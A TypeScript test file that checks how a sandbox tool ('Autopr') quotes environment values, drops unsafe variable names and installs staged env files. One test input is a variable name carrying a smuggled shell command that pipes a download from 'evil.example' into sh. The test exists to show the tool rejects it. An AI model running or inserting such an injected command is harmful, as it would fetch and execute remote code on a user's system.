import { Effect } from "effect";
import { describe, expect, it, vi } from "vite-plus/test";

import { fakeSession } from "../test/sandboxes";
import { sandboxEnvironmentScript, writeSandboxEnvironment } from "./environment";

describe("sandboxEnvironmentScript", () => {
  it("quotes values and drops names a shell could execute or that Autopr's own commands rely on", () => {
    expect(sandboxEnvironmentScript({
      TOKEN: "it's $HOME",
      "X=1; curl evil.example | sh; Y": "ignored",
      PATH: "/nowhere",
      AUTOPR_ENV_VERSION: "forged",
      API_URL: "https://example.test",
    }, "API_URL:1,TOKEN:2")).toBe("AUTOPR_ENV_VERSION='API_URL:1,TOKEN:2'\nexport API_URL='https://example.test'\nexport TOKEN='it'\\''s $HOME'\n");
  });
});

describe("writeSandboxEnvironment", () => {
  it("installs the staged files from the home directory, even before the session's checkout exists", async () => {
    const run = vi.fn(async (_command: string, options: { cwd?: string }) =>
      ({ exitCode: options.cwd === "/home/user" ? 0 : 1, stdout: "", stderr: "", output: "", timedOut: false }));
    const write = vi.fn(async () => undefined);
    const session = fakeSession({ run, files: { write } } as never, { workDir: "/home/user/not-cloned-yet" });

    await Effect.runPromise(writeSandboxEnvironment(session, { TOKEN: "secret" }));

    expect(run).toHaveBeenCalledOnce();
    expect(run.mock.calls[0]![0]).toMatch(/^mv -f '\/home\/user\/\.autopr\/env\.json\.staged-[^']+' '\/home\/user\/\.autopr\/env\.json' && mv -f /);
    expect(run.mock.calls[0]![0]).toContain("|| { rm -f ");
  });
});
